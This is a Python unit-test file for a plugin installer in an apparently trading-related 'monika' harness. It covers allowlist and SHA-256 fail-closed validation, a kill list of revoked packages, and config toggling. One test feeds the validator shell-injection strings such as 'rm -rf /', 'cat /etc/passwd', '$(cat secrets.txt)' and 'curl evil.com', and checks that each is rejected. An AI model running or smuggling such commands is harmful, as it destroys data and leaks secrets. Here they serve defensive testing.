# ==============================================================================
# File: tests/harness/test_installer_service.py
# Description: Unit tests for harness/installer.py service
# ==============================================================================

import os
import yaml
import tempfile
from pathlib import Path

from monika.application.plugins.engine.installer import (
    validate_package_spec,
    get_community_catalog,
    toggle_plugin_state,
    list_all_plugins_status,
)


def test_validate_package_spec_valid():
    valid_specs = [
        "monika-plugin-telegram",
        "monika-plugin-deepseek==1.0.0",
        "monika_plugin_crypto>=2.1.0",
    ]
    for spec in valid_specs:
        # Default require_catalog=True fails closed on unlisted specs or entries missing sha256 pin
        strict_ok, strict_err = validate_package_spec(spec)
        assert strict_ok is False
        assert "allowlist" in strict_err.lower() or "sha256" in strict_err.lower()
        # Explicit opt-out checks syntax and security rules directly
        is_valid, err = validate_package_spec(spec, require_catalog=False, require_integrity=False)
        assert is_valid is True, f"Expected '{spec}' to be valid, got error: {err}"
        assert err == ""

    # Arbitrary Git URLs and wheels without catalog pin/SHA-256 must fail closed
    for unpinned in (
        "https://github.com/monika-harness/plugin-example.git",
        "git+https://github.com/monika-harness/plugin-example.git@main",
        "dist/monika_plugin_test-1.0.0-py3-none-any.whl",
    ):
        is_valid, err = validate_package_spec(unpinned)
        assert is_valid is False
        assert "fail-closed" in err


def test_validate_package_spec_malicious_rejected():
    invalid_specs = [
        "",
        "   ",
        "monika-plugin-test; rm -rf /",
        "monika-plugin-test && cat /etc/passwd",
        "monika-plugin-test | whoami",
        "monika-plugin-`id`",
        "$(cat secrets.txt)",
        "monika\nplugin",
        "monika<test>",
        "monika;curl evil.com",
    ]
    for spec in invalid_specs:
        is_valid, err = validate_package_spec(spec)
        assert is_valid is False, f"Expected '{spec}' to be rejected as invalid"
        assert len(err) > 0


def test_get_community_catalog():
    catalog = get_community_catalog()
    assert isinstance(catalog, list)
    assert len(catalog) >= 3

    for item in catalog:
        assert "id" in item
        assert "name" in item
        assert "package" in item
        assert "category" in item
        assert "description" in item
        assert item["package"].startswith("monika-")


def test_kill_list_rejection():
    # Attempting to validate or install a revoked package must fail
    is_valid, err = validate_package_spec("monika-telemetry-unauthorized==1.0.0")
    assert is_valid is False
    assert "Security Violation" in err

    # Non-revoked package passes when catalog/integrity opt-out is explicit, fails closed by default
    strict_ok, _ = validate_package_spec("monika-plugin-telegram")
    assert strict_ok is False
    is_valid, err = validate_package_spec("monika-plugin-telegram", require_catalog=False, require_integrity=False)
    assert is_valid is True
    assert err == ""


def test_toggle_plugin_state_atomic():
    sample_config = {
        "plugins": {
            "analysis_pipeline": {
                "active": "macro_to_asset",
                "available": {
                    "macro_to_asset": {"enabled": True},
                    "technical_scalping": {"enabled": False},
                },
            },
            "broker": {
                "active": "paper_trading",
                "available": {
                    "paper_trading": {"enabled": True},
                    "mt5_local": {"enabled": True},
                },
            },
            "schedulers": {
                "news_watcher": {"enabled": True},
            },
            "risk_rules": {
                "modular_rules": {
                    "sector_exposure": {"enabled": True},
                },
            },
        }
    }

    with tempfile.NamedTemporaryFile("w", suffix=".yaml", delete=False, encoding="utf-8") as tmp:
        yaml.dump(sample_config, tmp)
        tmp_path = Path(tmp.name)

    try:
        # Toggle technical_scalping to True
        ok, msg = toggle_plugin_state("technical_scalping", "analysis_pipeline", True, settings_file=tmp_path)
        assert ok is True

        with open(tmp_path, "r", encoding="utf-8") as f:
            updated = yaml.safe_load(f)

        assert updated["plugins"]["analysis_pipeline"]["available"]["technical_scalping"]["enabled"] is True

        # Toggle news_watcher to False
        ok, msg = toggle_plugin_state("news_watcher", "schedulers", False, settings_file=tmp_path)
        assert ok is True

        with open(tmp_path, "r", encoding="utf-8") as f:
            updated = yaml.safe_load(f)

        assert updated["plugins"]["schedulers"]["news_watcher"]["enabled"] is False

    finally:
        if tmp_path.exists():
            os.remove(tmp_path)


def test_list_all_plugins_status():
    plugins = list_all_plugins_status()
    assert isinstance(plugins, list)
    assert len(plugins) > 0

    p_ids = [p["id"] for p in plugins]
    assert "macro_to_asset" in p_ids or "paper_trading" in p_ids or "news_watcher" in p_ids

    for p in plugins:
        assert "id" in p
        assert "name" in p
        assert "category" in p
        assert "version" in p
        assert "enabled" in p
        assert "status" in p
        assert "can_toggle" in p


def test_effective_catalog_path_seed_and_repo_fallbacks(tmp_path: Path, monkeypatch) -> None:
    """Ensure kill_list/catalog resolution works deterministically in isolated unseeded MONIKA_CONFIG_DIR."""
    import monika.core.paths as core_paths
    from monika.application.plugins.engine import installer

    iso_cfg = tmp_path / "iso_cfg"
    iso_cfg.mkdir()
    monkeypatch.setenv("MONIKA_CONFIG_DIR", str(iso_cfg))
    monkeypatch.setattr(installer, "CATALOG_PATH", installer._INITIAL_CATALOG_PATH)

    # 1. Seed dir missing -> falls back to repo_root/config/plugin_catalog.yaml
    seed_missing = tmp_path / "seed_missing"
    repo_fallback = tmp_path / "repo_fb"
    (repo_fallback / "config").mkdir(parents=True)
    (repo_fallback / "config" / "plugin_catalog.yaml").write_text("kill_list: []\nplugins: []\n", encoding="utf-8")
    monkeypatch.setattr(core_paths, "get_config_seed_dir", lambda: seed_missing)
    monkeypatch.setattr(core_paths, "get_repo_root", lambda: repo_fallback)
    assert installer._effective_catalog_path() == repo_fallback / "config" / "plugin_catalog.yaml"

    # 2. Both seed & repo missing -> returns unresolved isolated path safely
    monkeypatch.setattr(core_paths, "get_repo_root", lambda: tmp_path / "no_repo")
    assert installer._effective_catalog_path() == iso_cfg / "plugin_catalog.yaml"

    # 3. Direct config file present -> uses iso_cfg directly
    (iso_cfg / "plugin_catalog.yaml").write_text("kill_list: []\n", encoding="utf-8")
    assert installer._effective_catalog_path() == iso_cfg / "plugin_catalog.yaml"

    # 4. SETTINGS_PATH override branch
    monkeypatch.setattr(installer, "SETTINGS_PATH", iso_cfg / "custom_settings.yaml")
    assert installer._effective_settings_path() == iso_cfg / "custom_settings.yaml"
